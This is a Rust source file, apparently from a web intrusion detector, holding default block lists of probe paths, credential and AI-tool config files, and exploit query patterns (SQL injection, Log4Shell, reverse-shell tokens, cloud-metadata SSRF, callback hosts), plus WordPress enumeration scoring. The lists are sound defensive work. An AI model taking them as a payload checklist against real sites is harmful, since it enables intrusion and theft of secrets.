use std::collections::HashMap;
use std::net::IpAddr;
use std::sync::Mutex;
use std::time::Duration;

use chrono::{DateTime, Utc};

use ipnet::IpNet;

use crate::detector::Detector;
use crate::detectors::agent_marks::{
    agent_target_marker, authority_host, control_like_path, control_stem, is_proxy_judge_host,
    split_absolute_target, staging_directory, wordlist_word, TargetMark,
};
use crate::detectors::netkey::source_key;
use crate::detectors::payload_wave::PayloadWave;
use crate::http_path::{
    decode_query, decoded_base64_tokens, log_hex_to_percent, normalize_path_full, split_target,
    sql_canonical,
};
use crate::models::{Action, DetectionSignal, EventType, NormalizedEvent};

/// Default prefix paths (`starts_with` on the raw request target).
pub fn default_probe_paths() -> Vec<String> {
    ["/wp-login.php", "/xmlrpc.php", "/.env", "/phpmyadmin", "/wp-admin"]
        .iter()
        .map(|s| s.to_string())
        .collect()
}

/// Default segment patterns: matched case-insensitively anywhere in the path
/// (query excluded, also after one percent-decode), only on a segment
/// boundary — the pattern must start a path segment and be followed by the
/// end of the path or one of `/ . - _ ~`. So `/.git` catches
/// `/kontakt/.git/config` and `/.git-credentials` but not `/.github/` or
/// `/.gitignore-tips`; `/.env` catches `/app/.env.bak` but not `/.environment`.
pub fn default_segment_paths() -> Vec<String> {
    [
        "/.git",
        "/.svn",
        "/.hg",
        "/.env",
        "/.aws",
        "/.ssh",
        "/.DS_Store",
        "/.htpasswd",
        "/vendor/phpunit",
        // 2026-10-22 production review: credential files of developer and
        // AI-agent tooling, Vite dev-server file access (CVE-2025-30208).
        "/.claude",
        "/.docker",
        "/.npmrc",
        "/.netrc",
        "/.pypirc",
        "/.gitconfig",
        "/@fs/",
        // AI-assistant / MCP files at the web root.
        "/.mcp.json",
        "/.mcp",
        "/.cursor",
        "/.codex",
        "/.gemini",
        "/.continue",
        "/.windsurf",
        "/.windsurfrules",
        "/.cursorrules",
        "/.clinerules",
        "/.aider",
        "/.roo",
        "/.github/copilot-instructions.md",
        "/.vscode/mcp.json",
        "/.config/claude",
        "/.bzr",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

/// Default query patterns: case-insensitive substrings looked for in the
/// query string and in the path. Checked on the raw text, after one and two
/// percent-decodes (`%252e%252e%252f` → `%2e%2e%2f` → `../`) and on the
/// SQL-folded form ([`sql_canonical`] of the form-decoded text: `+` = space,
/// `/**/` comments and whitespace runs = one space). Each is an exploit
/// primitive that has no business in a normal URL (pearcmd/peclcmd LFI→RCE,
/// PHP-CGI argument injection, traversal to system files, Log4Shell, SQL
/// injection, reflected XSS).
///
/// The SQL patterns are multi-word on purpose: a shop search or a library
/// catalogue gets plain words (`select`, `union`, even the title "European
/// Union select committee"), so `union select` alone is not a default — only
/// `union select` followed by a typical injection token.
pub fn default_query_patterns() -> Vec<String> {
    [
        "pearcmd",
        "peclcmd",
        "allow_url_include",
        "auto_prepend_file",
        "/etc/passwd",
        "/proc/self/environ",
        "win.ini",
        "..%2f",
        "php://filter",
        "php://input",
        "jndi:",
        // SQL injection (sqlmap and manual probes, 2026-10-22 review).
        "union all select",
        "union distinct select",
        "union select null",
        "union select 0x",
        "union select 1",
        "union select '",
        "union select \"",
        "union select (",
        "union select @@",
        "union select char(",
        "union select concat",
        "union select md5(",
        "extractvalue(",
        "updatexml(",
        "information_schema",
        "concat(0x",
        "sleep(",
        "benchmark(",
        "waitfor delay",
        "dbms_pipe.receive_message(",
        "' or '1'='1",
        "\" or \"1\"=\"1",
        "' or 1=1",
        // Reflected XSS.
        "<script",
        // 2026-11-27 review (targeted, low-volume exploitation): payload
        // classes the lists above missed — server-side template injection
        // probes, command injection / reverse shells, SSRF to cloud
        // metadata, obfuscated Log4Shell lookups, PHP code injection.
        // (Traversal inside a parameter is `detect_traversal`'s job.)
        "{{7*",
        "${7*",
        "#{7*",
        "<%= 7*",
        "__class__",
        "__globals__",
        "__subclasses__",
        "/dev/tcp/",
        "/bin/sh",
        "/bin/bash",
        "bash -i",
        "bash -c",
        "wget http",
        "curl http",
        "cmd.exe",
        "base64_decode(",
        "shell_exec(",
        "passthru(",
        "phpinfo()",
        "<?php",
        "<?=",
        "169.254.169.254",
        "metadata.google.internal",
        "100.100.100.200",
        "gopher://",
        "dict://",
        "ldap://",
        "ldaps://",
        "rmi://",
        "${::-",
        "${lower:",
        "${upper:",
        "${env:",
        "${sys:",
        // sqlmap boundary / column-count probes.
        "order by 1-- ",
        "order by 1000",
        "(select (elt(",
        "and (select ",
        "pg_sleep(",
        // Out-of-band callback hosts, SQL shell primitives, forged tokens, odd traversal encodings, PHP session-file inclusion.
        ".oast.fun",
        ".oast.pro",
        ".oast.live",
        ".oast.site",
        ".oast.online",
        ".oast.me",
        // (written as a URL carries them: with the subdomain dot or the
        // path slash, so the bare name typed into a search box is not one)
        ".interact.sh",
        ".oastify.com",
        ".burpcollaborator.net",
        "webhook.site/",
        ".m.pipedream.net",
        ".requestcatcher.com",
        ".dnslog.cn",
        ".ceye.io",
        "xp_cmdshell",
        "into outfile",
        "into dumpfile",
        "load_file(",
        // Unsigned tokens (`{"alg":"none"` in its base64 spellings), lower-cased.
        "eyjhbgcioijub25li",
        "eyjhbgcioijob25li",
        "eyjhbgcioijot05fi",
        "eyjhbgcioiaibm9uzs",
        "lcjhbgcioijub25l",
        "notvalidb64",
        "deadbeefdeadbeefdeadbeef",
        "osprobe_",
        // Fixed canaries and cache-probe parameters of the frameworks, and
        // the key of a webshell family they plant.
        "k=x9f3c2b7e",
        "xsstest123",
        "redam0n1337",
        "xalg0r1xtest",
        "rdmncb=",
        "dmcb=dm1",
        "clpztest",
        "clpzhost=",
        "clpzcloak=",
        "raptorcb=",
        "raptornosuchparam",
        "raptor_probe",
        "%c0%ae",
        "..;/",
        "%u002f",
        "%252e%252e",
        "....//....//",
        "/tmp/sess_",
        "/var/lib/php/sessions",
        "php_session_upload_progress",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

/// Default exact paths (path without query, trailing `/` ignored,
/// case-insensitive): reconnaissance for exposed MCP / OpenAI-compatible LLM
/// endpoints, plus root-level stack-fingerprinting / secret files. Exact
/// match only, so `/mcp-news` or `/blog/mcp` never match.
/// Deliberately **not** included: `/.well-known/mcp` and `/llms.txt`
/// (legitimate discovery files AI agents may fetch) and `/sse` (too generic).
pub fn default_exact_paths() -> Vec<String> {
    [
        "/mcp",
        "/api/mcp",
        "/v1/models",
        // 2026-11-27: stack fingerprinting and secret files that a targeted
        // (low-noise) reconnaissance asks for before choosing an exploit.
        // Root-level only and exact, so an application's own
        // `/app/package.json` or `/docs/swagger.json` is not affected.
        "/composer.json",
        "/composer.lock",
        "/package.json",
        "/package-lock.json",
        "/yarn.lock",
        "/server-status",
        "/server-info",
        "/phpinfo.php",
        "/info.php",
        "/actuator/env",
        "/actuator/heapdump",
        "/sftp-config.json",
        "/.vscode/sftp.json",
        "/docker-compose.yml",
        "/docker-compose.yaml",
        "/terraform.tfstate",
        "/wp-config.php.bak",
        "/wp-config.php~",
        "/wp-config.bak",
        "/solr/admin/info/system",
        "/_cat/indices",
        // 2026-12: control request of the ARTEX LLM attack-agent framework
        // before fuzzing (learns what a 404 looks like; FBI IC3 PSA
        // 2026-12-05). A tool fingerprint nobody requests by accident.
        "/zzz-nonexistent-xyz123",
        // MCP / model-server discovery and bare wordlist words.
        "/api/tags",
        "/v1/chat/completions",
        "/xmlrpc",
        "/jsonrpc",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

/// Default upload directories in which a server-side script is never a
/// legitimate request target (WordPress, Drupal, Magento media). A request
/// for `/wp-content/uploads/2026/11/x.php` is either a probe for someone
/// else's webshell or the use of a dropped one; both get a single-hit ban.
pub fn default_upload_script_dirs() -> Vec<String> {
    [
        "/wp-content/uploads/",
        "/sites/default/files/",
        "/pub/media/",
        // Magento SessionReaper-style chain: uploaded file, then a check for
        // `/media/custom_options/quote/<x>/<y>/<n>index.php`.
        "/media/custom_options/",
    ]
        .iter()
        .map(|s| s.to_string())
        .collect()
}

/// Script extensions checked inside `upload_script_dirs`.
const UPLOAD_SCRIPT_EXTENSIONS: &[&str] = &[
    ".php", ".php3", ".php4", ".php5", ".php7", ".php8", ".phtml", ".pht", ".phar", ".jsp",
    ".jspx", ".asp", ".aspx",
];

/// Two-level traversal inside a query parameter (`?f=../../wp-config.php`,
/// `?f=..\\..\\x`), looked for in the query only (raw and after one / two
/// percent-decodes) when traversal detection is on. A `..` in the *path* is
/// judged by whether it escapes the root instead.
const QUERY_TRAVERSAL: &[&str] = &["../../", "..\\..\\"];

/// Default **soft** reconnaissance paths (exact, like `exact_paths`):
/// stack-fingerprinting files that a real visitor or a search engine rarely
/// asks for, but a single request is no proof. Each distinct soft pattern
/// a source hits within [`DEFAULT_SOFT_WINDOW_SECS`] is a weak signal
/// (36 points); three distinct ones reach the scoring threshold (100) and
/// ban the source for [`DEFAULT_SOFT_BAN_SECS`]. This is the low-noise,
/// "look first, exploit later" reconnaissance of targeted (often
/// tool- or LLM-driven) attacks, which never trips a rate threshold.
pub fn default_soft_paths() -> Vec<String> {
    [
        // CMS version / install files
        "/readme.html",
        "/readme.txt",
        "/license.txt",
        "/changelog.txt",
        "/changelog.md",
        "/core/changelog.txt",
        "/core/install.php",
        "/core/misc/drupal.js",
        "/magento_version",
        "/administrator/manifests/files/joomla.xml",
        "/wp-includes/wlwmanifest.xml",
        // WordPress user enumeration (collection, not a single user page)
        "/wp-json/wp/v2/users",
        // API description / framework introspection
        "/swagger.json",
        "/swagger.yaml",
        "/swagger-ui.html",
        "/swagger-ui",
        "/swagger",
        "/openapi.json",
        "/openapi.yaml",
        "/api-docs",
        "/v2/api-docs",
        "/v3/api-docs",
        "/api/swagger.json",
        "/graphiql",
        "/actuator",
        "/actuator/health",
        "/actuator/info",
        "/api/v1/status",
        // web server / platform config files
        "/.htaccess",
        "/web.config",
        "/crossdomain.xml",
        "/elmah.axd",
        "/trace.axd",
        // MCP discovery: one request may be an assistant acting for a
        // visitor, three different ones are a sweep.
        "/sse",
        "/mcp/sse",
        "/.well-known/mcp",
        "/.well-known/mcp.json",
        // Instruction files of coding assistants left in a web root.
        "/claude.md",
        "/agents.md",
        "/gemini.md",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

/// Default soft query patterns: case-insensitive substrings of `&` + the
/// percent-decoded query, so `&author=` anchors a parameter name
/// (`?author=1`, but not `?post_author=1`).
pub fn default_soft_query_patterns() -> Vec<String> {
    ["rest_route=/wp/v2/users", "&author=", "&xdebug_session_start=", "&phpinfo="]
        .iter()
        .map(|s| s.to_string())
        .collect()
}

/// Soft tier: how long a source's distinct soft hits are remembered
/// (= scoring's default accumulation window).
pub const DEFAULT_SOFT_WINDOW_SECS: u64 = 1800;
/// Ban asked for by soft signals once they add up (24 h).
pub const DEFAULT_SOFT_BAN_SECS: u64 = 86_400;
/// Severity / confidence of one soft hit: 40 × 0.9 = 36 points.
const SOFT_SEVERITY: u8 = 40;
const SOFT_CONFIDENCE: f32 = 0.9;
/// Sources tracked by the soft tier at most.
const SOFT_MAX_SOURCES: usize = 100_000;

/// Soft-tier memory: per source, (start of its window, soft pattern ids hit).
/// Per source: the soft ids that drew a signal, each with the time of it.
type SoftSeen = HashMap<IpNet, Vec<(u64, DateTime<Utc>)>>;

/// Distinct soft hits remembered per source and window (three already ban).
const SOFT_MAX_IDS: usize = 32;
/// Least time between two sweeps of a full soft table.
const SOFT_SWEEP_GAP_SECS: i64 = 60;
/// Soft ids of dynamic hits (enumerated values, proxied hosts) carry this bit.
const SOFT_DYNAMIC: u64 = 1 << 63;
/// Statuses of an absolute-form request nobody served.
const PROXY_DEAD_STATUSES: &[u16] = &[400, 403, 404, 405, 421, 444];
/// Built-in exact paths that are a probe only where the site refuses them:
/// an application may well have an endpoint of that name.
const REFUSED_ONLY_EXACT: &[&str] = &["/api/tags", "/v1/chat/completions", "/xmlrpc", "/jsonrpc"];
/// Longest piece of request text copied into the reason of a scored signal
/// (the scoring engine keeps those for its whole window).
const LABEL_MAX_CHARS: usize = 64;

/// How the site answered, as far as the rules care.
#[derive(Debug, Clone, Copy)]
struct Answer {
    status: u16,
    /// 2xx or 304: the site has something under that name.
    served: bool,
    /// A client error other than 429 (we slowed it down) and 499 (it hung
    /// up): the site said no. A redirect is neither served nor refused.
    refused: bool,
}

impl Answer {
    /// Sent elsewhere (a 3xx other than 304).
    fn redirected(self) -> bool {
        (300..400).contains(&self.status) && self.status != 304
    }
}

impl Answer {
    fn of(status: u16, event_type: &EventType) -> Self {
        if status == 0 {
            // A parser without the status: go by the event class.
            return Self {
                status,
                served: matches!(event_type, EventType::HttpRequest),
                refused: matches!(event_type, EventType::Http4xx),
            };
        }
        Self {
            status,
            served: (200..300).contains(&status) || status == 304,
            refused: (400..500).contains(&status) && status != 429 && status != 499,
        }
    }
}

/// Request text made safe for a signal reason: control characters replaced,
/// length capped.
fn label_text(text: &str) -> String {
    let mut out: String = text
        .chars()
        .take(LABEL_MAX_CHARS)
        .map(|c| if c.is_control() { '?' } else { c })
        .collect();
    if text.chars().nth(LABEL_MAX_CHARS).is_some() {
        out.push('…');
    }
    out
}

/// Kind of a hit on a word of a framework's wordlist (a probe only where
/// the site does not serve the path).
const WORDLIST_KIND: &str = "wordlist word";

/// Screens of the WordPress dashboard that load `admin.php` first: an
/// anonymous request is sent to the login page, so a served one is a
/// logged-in user's. Files of `/wp-admin/` that answer anyone
/// (`load-scripts.php`, `admin-ajax.php`, `install.php`, the includes that
/// print `-1`) are not listed.
const WP_LOGIN_SCREENS: &[&str] = &[
    "about.php", "admin.php", "comment.php", "contribute.php", "credits.php", "customize.php",
    "edit-comments.php", "edit-tags.php", "edit.php", "erase-personal-data.php",
    "export-personal-data.php", "export.php", "freedoms.php", "import.php", "index.php",
    "link-add.php", "link-manager.php", "link.php", "media-new.php", "media-upload.php", "media.php",
    "my-sites.php", "nav-menus.php", "options-discussion.php", "options-general.php",
    "options-media.php", "options-permalink.php", "options-privacy.php", "options-reading.php",
    "options-writing.php", "options.php", "plugin-editor.php", "plugin-install.php", "plugins.php",
    "post-new.php", "post.php", "privacy-policy-guide.php", "privacy.php", "profile.php",
    "revision.php", "settings.php", "site-editor.php", "site-health.php", "site-info.php",
    "site-new.php", "site-settings.php", "site-themes.php", "site-users.php", "sites.php", "term.php",
    "theme-editor.php", "theme-install.php", "themes.php", "tools.php", "update-core.php",
    "update.php", "upload.php", "user-edit.php", "user-new.php", "users.php", "widgets.php",
];

/// The request target asks, letter for letter, for a dashboard screen that
/// only a logged-in user is served (see [`WP_LOGIN_SCREENS`]):
/// `/wp-admin/post.php`, with nothing before it, nothing after it, nothing
/// encoded and no other case. That is what a browser sends, and the only
/// spelling for which the answer is the screen's. Anything looser is a page
/// an anonymous visitor can be served: WordPress answers 200 to
/// `/search/x/wp-admin/post.php/` (a search), a server with PATH_INFO to
/// `/wp-cron.php/wp-admin/post.php`.
///
/// The bare directory is not a screen: sites that are not a WordPress
/// answer `/wp-admin/` with a page of their own (seen in our logs, served
/// to scanners). A WordPress installed below the root of its site is not
/// covered.
pub(super) fn is_wp_admin_screen(target: &str) -> bool {
    let (path, _) = split_target(target);
    let Some(page) = path.strip_prefix("/wp-admin/") else {
        return false;
    };
    // Multisite keeps network and user screens one level down.
    let page = page.strip_prefix("network/").or_else(|| page.strip_prefix("user/")).unwrap_or(page);
    WP_LOGIN_SCREENS.contains(&page)
}

/// `path` (normalised, lower-cased, no trailing `/`) is under the
/// WordPress dashboard.
fn under_wp_admin(path: &str) -> bool {
    path == "/wp-admin" || path.starts_with("/wp-admin/")
}

/// `path` (normalised, lower-cased, no trailing `/`) is a route of the
/// WordPress REST API: `/wp-json/…`, `/index.php/wp-json/…`, and the same
/// behind the one language segment multilingual plugins add
/// (`/en/wp-json/…`). Only there: WordPress serves `/search/wp-json/…` as a
/// search page.
pub(super) fn is_rest_path(path: &str) -> bool {
    fn at(p: &str) -> bool {
        p == "/wp-json" || p.starts_with("/wp-json/")
    }
    fn language(seg: &str) -> bool {
        let (lang, region) = seg.split_once(['-', '_']).unwrap_or((seg, "xx"));
        (2..=3).contains(&lang.len())
            && (2..=4).contains(&region.len())
            && lang.bytes().all(|b| b.is_ascii_lowercase())
            && region.bytes().all(|b| b.is_ascii_alphanumeric())
    }
    let p = path.strip_prefix("/index.php").unwrap_or(path);
    at(p)
        || p.strip_prefix('/')
            .and_then(|rest| rest.find('/').map(|i| rest.split_at(i)))
            .is_some_and(|(seg, rest)| language(seg) && at(rest))
}

fn dynamic_soft_id(label: &str) -> u64 {
    let h = blake3::hash(label.as_bytes());
    let mut b = [0u8; 8];
    b.copy_from_slice(&h.as_bytes()[..8]);
    u64::from_le_bytes(b) | SOFT_DYNAMIC
}

/// Longest account id, in digits, once its leading zeros are dropped.
const MAX_ID_DIGITS: usize = 20;
/// Characters other than digits an `author=` value may carry and still be
/// read as an id when the site only redirected it (`3x`, `-3`, `1,2`).
const AUTHOR_MAX_JUNK: usize = 4;
/// Query parameters PHP reads from one request unless the site raised
/// `max_input_vars`.
const PHP_MAX_INPUT_VARS: usize = 1000;
/// How long a source that was served a dashboard screen counts as a
/// logged-in user of that site.
const EDITOR_TTL_SECS: i64 = 12 * 3600;
/// Logged-in sources remembered at once.
const EDITOR_MAX: usize = 20_000;
/// Per (source, site): when a dashboard screen was last served to it, and
/// when a full table was last swept.
#[derive(Default)]
struct Editors {
    seen: HashMap<(IpNet, u64), DateTime<Utc>>,
    swept: Option<DateTime<Utc>>,
}

/// Soft patterns about WordPress accounts. They count when the site refused
/// or redirected the request; served, slowed down or failed, it says nothing
/// about who asked (see [`user_enumeration`]).
const ACCOUNT_SOFT_PATTERNS: &[&str] = &["/wp-json/wp/v2/users", "rest_route=/wp/v2/users", "&author="];

/// `raw` (a decoded parameter name, in the case it was sent) reaches WordPress as
/// `name`: PHP cuts the name at a NUL byte, drops leading spaces, and turns
/// `.`, space and an unclosed `[` into `_` (`rest.route`, `rest route`,
/// `rest[route` are all `rest_route`). `name[]` is an array, which WordPress
/// does not read as an account id or a route.
pub(super) fn php_name_is(raw: &str, name: &str) -> bool {
    let raw = raw.split('\0').next().unwrap_or("").trim_start_matches(' ');
    raw.len() == name.len()
        && raw.bytes().zip(name.bytes()).all(|(r, n)| r == n || (n == b'_' && matches!(r, b'.' | b' ' | b'[')))
}

/// A WordPress account enumeration step, labelled per enumerated value so
/// that walking ids counts as many reconnaissance hits (one generic pattern
/// would count once): `?author=N`, `/wp-json/wp/v2/users/N`,
/// `?rest_route=/wp/v2/users/N`, and filtered listings of the users
/// collection.
///
/// Values are read the way PHP and WordPress read them, or the same walk in
/// another spelling would count once:
/// * the query is split on `&` before it is decoded (an encoded `&` is part
///   of a value), the last of a repeated parameter wins, PHP folds
///   `rest.route` into `rest_route` (see [`php_name_is`]) and tells
///   `AUTHOR` from `author`;
/// * PHP stops reading at `max_input_vars` parameters. Past that many the
///   request is read both ways (the first [`PHP_MAX_INPUT_VARS`] and all of
///   them) and both readings are in the label, whatever the site's limit;
/// * an id is an integer (`0001` is `1`), of `author=` only the digits are
///   kept. With more than [`AUTHOR_MAX_JUNK`] other characters around them
///   the value counts only when the site **refused** it: redirected, it is
///   a search for a name on some other application;
/// * a `rest_route` in the query wins over the route in the path, unless it
///   is empty or `0` (WordPress then serves the page, not the API); its
///   trailing `/` is dropped and one final newline is ignored, as the
///   route patterns do;
/// * a listing filter may be an array (`include[]=3` is `include=3`).
///
/// The route the question came by is part of the label (`... via
/// /?rest_route`): a site answers under one of `/wp-json/`,
/// `/index.php/wp-json/`, `/?rest_route=`, and its editor uses that one; a
/// tool that was refused tries the others, and each try is a step.
///
/// Which answers count:
/// * a REST lookup when the site **refused** it, and not with **403**.
///   Served, it is the block editor of a logged-in author (it asks for users
///   with `context=view` as well as `context=edit`) or a site that
///   publishes its user list. WordPress answers 403 to a user who is logged
///   in but may not see the record (an editor's author blocks, an expired
///   nonce) and 401 to an anonymous caller. A redirect, 429, 499 or 5xx
///   says nothing about who asked. A lookup with `_envelope` counts when it
///   was served too: WordPress then wraps its refusal in HTTP 200.
/// * `?author=N` when the site refused it or **redirected** it, on any path
///   outside the dashboard and the REST API (where `author` filters a list
///   of posts): WordPress redirects to `/author/<login>/` from
///   every page that takes the parameter (`/category/news/?author=3` as
///   well as `/?author=3`), and that redirect is the leak. Served, it is
///   the author archive of a site with plain permalinks.
///
/// A logged-in editor is refused too (404 for the author of a post whose
/// account was deleted); the caller leaves those out, see
/// [`PathProbeDetector::is_editor`].
fn user_enumeration(target: &str, ans: Answer) -> Option<String> {
    let refused = ans.refused && ans.status != 403;
    let moved = ans.refused || ans.redirected();
    if !(refused || moved || ans.served) {
        return None;
    }
    // Cheap gate: almost no request is one of these.
    let raw = target.to_ascii_lowercase();
    if !(raw.contains('%') || raw.contains("author") || raw.contains("/users")) {
        return None;
    }
    if !(refused || moved) && !percent_decode(&raw).to_lowercase().contains("envelope") {
        return None;
    }
    let once = normalize_path_full(target, 1);
    let lc = once.path.to_lowercase();
    let path = lc.trim_end_matches('/');
    let (_, query) = split_target(target);
    let params: Vec<(String, String)> = query
        .split('&')
        .filter(|kv| !kv.is_empty())
        .map(|kv| {
            let (k, v) = kv.split_once('=').unwrap_or((kv, ""));
            // Names keep their case: to PHP `AUTHOR` is another parameter,
            // and must not stand in for `author` (or hide it).
            (decode_query(k), decode_query(v).to_lowercase())
        })
        .collect();
    let read = |params: &[(String, String)]| account_question(path, params, refused, moved, ans.served);
    let all = read(&params);
    if params.len() <= PHP_MAX_INPUT_VARS {
        return all;
    }
    match (read(&params[..PHP_MAX_INPUT_VARS]), all) {
        (Some(head), Some(all)) if head != all => Some(format!("{head} | {all}")),
        (head, all) => head.or(all),
    }
}

/// [`user_enumeration`] for one reading of the query. `path` is normalised,
/// lower-cased and without its trailing `/`; names and values of `params`
/// are decoded, the values lower-cased.
fn account_question(
    path: &str,
    params: &[(String, String)],
    refused: bool,
    moved: bool,
    served: bool,
) -> Option<String> {
    const USERS: &str = "/wp/v2/users";
    const FILTERS: [&str; 6] = ["search", "slug", "page", "offset", "include", "exclude"];
    fn canon(digits: &str) -> Option<&str> {
        let t = digits.trim_start_matches('0');
        (t.len() <= MAX_ID_DIGITS).then_some(if t.is_empty() { "0" } else { t })
    }
    fn rest_id(s: &str) -> Option<&str> {
        let n = s.bytes().take_while(u8::is_ascii_digit).count();
        let rest = &s[n..];
        // The route patterns end in `$`, which a final newline passes.
        if n == 0 || !(rest.is_empty() || rest == "\n" || rest.starts_with('/')) {
            return None;
        }
        canon(&s[..n])
    }
    // One pass, the last value of each name: what PHP keeps.
    let mut author: Option<&str> = None;
    let mut route: Option<&str> = None;
    let mut envelope = false;
    let mut filters: [Option<&str>; 6] = [None; 6];
    for (k, v) in params {
        if php_name_is(k, "author") {
            author = Some(v);
        } else if php_name_is(k, "rest_route") {
            route = Some(v);
        } else if php_name_is(k.split_once('[').map_or(k.as_str(), |(base, _)| base), "_envelope") {
            // `isset($_GET['_envelope'])`: an array is set too.
            envelope = true;
        } else if let Some(i) = FILTERS.iter().position(|f| {
            // The REST API takes `include[]=3` for `include=3`.
            php_name_is(k, f) || k.split_once('[').is_some_and(|(base, _)| php_name_is(base, f))
        }) {
            filters[i] = Some(v);
        }
    }
    // `empty()` in PHP: with no route, or `0`, WordPress serves the page.
    let route = route.filter(|r| !r.is_empty() && *r != "0");
    let shown = if path.is_empty() { "/" } else { path };
    if refused || (served && envelope) {
        // What follows `/wp/v2/users` in the route asked, and the way it
        // came. WordPress reads `$_GET` before the route of the path.
        let asked = match route {
            Some(r) => {
                let r = r.trim_end_matches(['/', '\\']);
                r.strip_suffix('\n')
                    .unwrap_or(r)
                    .strip_prefix(USERS)
                    .map(|tail| (tail, format!("{}?rest_route", label_text(shown))))
            }
            None => path.find(USERS).map(|pos| {
                let end = pos + USERS.len();
                (&path[end..], label_text(&path[..end]))
            }),
        };
        if let Some((tail, via)) = asked {
            if let Some(id) = tail.strip_prefix('/').and_then(rest_id) {
                return Some(format!("wp user id {id} via {via}"));
            }
            if tail.is_empty() || tail == "\n" {
                let asked: Vec<String> = FILTERS
                    .iter()
                    .zip(filters)
                    .filter_map(|(name, v)| v.map(|v| format!("{name}={v}")))
                    .collect();
                if asked.is_empty() {
                    return Some(format!("wp users via {via}"));
                }
                let asked = asked.join("&");
                let mut label = format!("wp users {}", label_text(&asked));
                // The reason is capped; the id must not be, or a long
                // constant first value would make every listing the same.
                if asked.chars().count() > LABEL_MAX_CHARS {
                    label.push_str(&format!(" #{:08x}", dynamic_soft_id(&asked) as u32));
                }
                return Some(format!("{label} via {via}"));
            }
        }
    }
    // In the REST API `author` filters a collection of posts, and the
    // dashboard has its own list filters: neither asks for an account.
    // Both are told by the whole path: WordPress serves
    // `/search/wp-admin/?author=3` as a page, and redirects it to the
    // author's archive like any other.
    if moved && route.is_none() && !under_wp_admin(path) && !is_rest_path(path) {
        // WordPress keeps the digits (`preg_replace('|[^0-9,-]|', …)`). A
        // value that is mostly text and was only redirected is a search for
        // a name on some other application ("kowalski 1950"); refused, it
        // is the id walk a guard answered (`author=3aaaaa`).
        let v = author?;
        let digits = v.chars().filter(char::is_ascii_digit).count();
        if digits > 0 && (refused || v.chars().count() - digits <= AUTHOR_MAX_JUNK) {
            // A list is a set of integers to WordPress (`1,007` is authors 1
            // and 7); one too long for an integer is its largest.
            let kept: String = v.chars().filter(|c| c.is_ascii_digit() || *c == ',').collect();
            let mut ids: Vec<&str> =
                kept.split(',').filter(|p| !p.is_empty()).map(|p| canon(p).unwrap_or("max")).collect();
            ids.sort_unstable();
            ids.dedup();
            let ids = ids.join(",");
            let mut label = format!("wp author={}", label_text(&ids));
            if ids.chars().count() > LABEL_MAX_CHARS {
                label.push_str(&format!(" #{:08x}", dynamic_soft_id(&ids) as u32));
            }
            return Some(format!("{label} via {}", label_text(shown)));
        }
    }
    None
}

/// Referer prefixes a browser can send; a Referer outside these is set by a
/// tool and is checked for payloads.
const BROWSER_REFERER_SCHEMES: &[&str] = &["http://", "https://", "android-app://"];

pub use crate::http_path::percent_decode;

/// Default ban for a `query_patterns` hit (6 h). A single SQLi/XSS/LFI
/// token in a query string is weaker evidence than a request for a probe
/// path: search-engine crawlers follow URLs an attacker planted elsewhere
/// (`/catalogsearch/result/?q=…updatexml(…)`), and SQL injection is often
/// sent through residential proxies / mobile CGNAT whose addresses are
/// shared with real users. The ban is still immediate (sqlmap is stopped at
/// its first payload); repeat offenders are lengthened by the scoring
/// engine's recidive policy.
pub const DEFAULT_QUERY_BAN_SECS: u64 = 21_600;

/// Detects HTTP requests to suspicious/probed paths.
///
/// A single hit produces an immediate detection signal. Match kinds:
/// `paths` (prefix, case-sensitive, of the raw target **or** of the
/// normalised path — see [`crate::http_path`] — so `//xmlrpc.php` and
/// `/%78mlrpc.php` match `/xmlrpc.php`), `segment_paths` (segment anywhere
/// in the path), `query_patterns` (substring of the query or of the path,
/// raw / decoded / SQL-folded), `exact_paths`, and a path traversal that
/// climbs above the root (`/cgi-bin/.%2e/.%2e/bin/sh`).
pub struct PathProbeDetector {
    paths: Vec<String>,
    /// Lower-cased segment patterns.
    segment_paths: Vec<String>,
    /// Lower-cased query substrings.
    query_patterns: Vec<String>,
    /// `query_patterns` folded with [`sql_canonical`] (same order).
    query_patterns_folded: Vec<String>,
    /// Lower-cased exact paths without trailing `/`.
    exact_paths: Vec<String>,
    /// Lower-cased upload directories where a script request is a probe.
    upload_script_dirs: Vec<String>,
    /// Flag a `..` that escapes the document root.
    detect_traversal: bool,
    ban_duration: Duration,
    /// Ban for a `query_patterns` match (path, segment, exact and traversal
    /// matches use `ban_duration`).
    query_ban_duration: Duration,
    /// IPv6 ban prefix (128 = per address, the default here).
    ipv6_prefix: u8,
    /// Look for payloads inside base64 tokens of the query and the path.
    inspect_base64: bool,
    /// Look for payloads in a non-URL `Referer` (metadata `referer`).
    inspect_referer: bool,
    /// Lower-cased soft exact paths (no trailing `/`).
    soft_paths: Vec<String>,
    /// Lower-cased soft query substrings (matched on `&` + decoded query).
    soft_query_patterns: Vec<String>,
    soft_window: Duration,
    soft_ban_duration: Duration,
    /// Per source: (first hit of the current window, soft pattern ids seen).
    soft_seen: Mutex<SoftSeen>,
    /// When a full `soft_seen` was last swept.
    soft_swept: Mutex<Option<DateTime<Utc>>>,
    /// Sources a dashboard screen was served to, per site.
    editors: Mutex<Editors>,
    /// Optional under-attack state fed by payload hits.
    payload_wave: Option<PayloadWave>,
    /// Built-in marks of agentic tooling: control requests, brand tokens in
    /// the target, proxy probes ([`crate::detectors::agent_marks`]).
    agent_marks: bool,
    /// Count account enumeration per enumerated value (soft tier).
    user_enumeration: bool,
}

impl PathProbeDetector {
    /// All defaults: prefix, segment, query and exact lists, traversal on;
    /// 72 h bans, 6 h for a query pattern.
    pub fn new() -> Self {
        Self::with_config(default_probe_paths(), Duration::from_secs(259200)) // 72h
            .with_extended_matching(
                default_segment_paths(),
                default_query_patterns(),
                default_exact_paths(),
            )
            .with_traversal_detection(true)
            .with_upload_script_dirs(default_upload_script_dirs())
            .with_soft_tier(
                default_soft_paths(),
                default_soft_query_patterns(),
                Duration::from_secs(DEFAULT_SOFT_WINDOW_SECS),
                Duration::from_secs(DEFAULT_SOFT_BAN_SECS),
            )
            .with_query_ban_duration(Duration::from_secs(DEFAULT_QUERY_BAN_SECS))
            .with_agent_marks(true)
            .with_user_enumeration(true)
    }

    /// Create with custom prefix paths and ban duration (prefix matching
    /// only; add the other kinds with [`Self::with_extended_matching`] and
    /// [`Self::with_traversal_detection`]). Query-pattern matches use the
    /// same ban until [`Self::with_query_ban_duration`] sets their own.
    pub fn with_config(paths: Vec<String>, ban_duration: Duration) -> Self {
        Self {
